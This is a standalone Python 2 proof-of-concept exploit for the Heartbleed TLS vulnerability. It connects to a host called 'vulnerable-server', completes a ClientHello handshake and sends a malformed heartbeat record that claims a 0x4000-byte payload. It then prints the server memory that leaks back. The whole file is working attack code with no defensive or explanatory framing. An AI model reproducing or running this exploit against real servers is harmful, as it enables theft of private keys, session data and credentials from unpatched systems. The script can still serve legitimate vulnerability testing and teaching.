import socket
import struct
import time

HOST = "vulnerable-server"
PORT = 4433

def h2bin(hexstr):
    return hexstr.replace(" ", "").replace("\n", "").decode("hex")

def recvall(sock, length, timeout=5):
    end = time.time() + timeout
    data = ""

    while len(data) < length:
        if time.time() > end:
            break

        chunk = sock.recv(length - len(data))
        if not chunk:
            break

        data += chunk

    return data

def recv_record(sock):
    header = recvall(sock, 5)

    if len(header) < 5:
        return None, None, None

    content_type, version_major, version_minor, length = struct.unpack(">B B B H", header)
    payload = recvall(sock, length)

    return content_type, (version_major, version_minor), payload

def send_record(sock, content_type, version_major, version_minor, payload):
    header = struct.pack(">B B B H", content_type, version_major, version_minor, len(payload))
    sock.sendall(header + payload)

CLIENT_HELLO = h2bin("""
16 03 02 00 dc
01 00 00 d8
03 02
53 43 5b 90 9d 9b 72 0b bc 0c bc 2b 92 a8 48 97
cf bd 39 04 cc 16 0a 85 03 90 9f 77 04 33 d4 de
00
00 66
c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88 00 87
c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b
00 16 00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f
c0 1e 00 33 00 32 00 9a 00 99 00 45 00 44 c0 0e
c0 04 00 2f 00 96 00 41 c0 11 c0 07 c0 0c c0 02
00 05 00 04 00 15 00 12 00 09 00 14 00 11 00 08
00 06 00 03 00 ff
01
00
00 49
00 0b 00 04 03 00 01 02
00 0a 00 34 00 32 00 0e 00 0d 00 19 00 0b 00 0c
00 18 00 09 00 0a 00 16 00 17 00 08 00 06 00 07
00 14 00 15 00 04 00 05 00 12 00 13 00 01 00 02
00 03 00 0f 00 10 00 11
00 23 00 00
00 0f 00 01 01
""")

MALICIOUS_HEARTBEAT = h2bin("""
18 03 02 00 03
01 40 00
41
""")

def main():
    print("[+] Connecting to %s:%d" % (HOST, PORT))

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((HOST, PORT))

    print("[+] Sending ClientHello")
    sock.sendall(CLIENT_HELLO)

    server_hello_done = False

    while not server_hello_done:
        content_type, version, payload = recv_record(sock)

        if content_type is None:
            print("[-] No response during handshake")
            return

        print("[+] Got TLS record: type=%d version=%s length=%d" %
              (content_type, version, len(payload)))

        if content_type == 22:
            if "\x0e" in payload:
                server_hello_done = True

    print("[+] ServerHelloDone received")
    print("[+] Sending malformed heartbeat")

    sock.sendall(MALICIOUS_HEARTBEAT)

    while True:
        content_type, version, payload = recv_record(sock)

        if content_type is None:
            print("[-] No heartbeat response")
            break

        print("[+] Got TLS record: type=%d version=%s length=%d" %
              (content_type, version, len(payload)))

        if content_type == 24:
            print("[!!!] Heartbeat response received")
            print("[!!!] Leaked bytes:")
            print(payload.encode("hex"))
            print(payload)
            break

        if content_type == 21:
            print("[-] TLS alert received")
            print(payload.encode("hex"))
            break

    sock.close()

if __name__ == "__main__":
    main()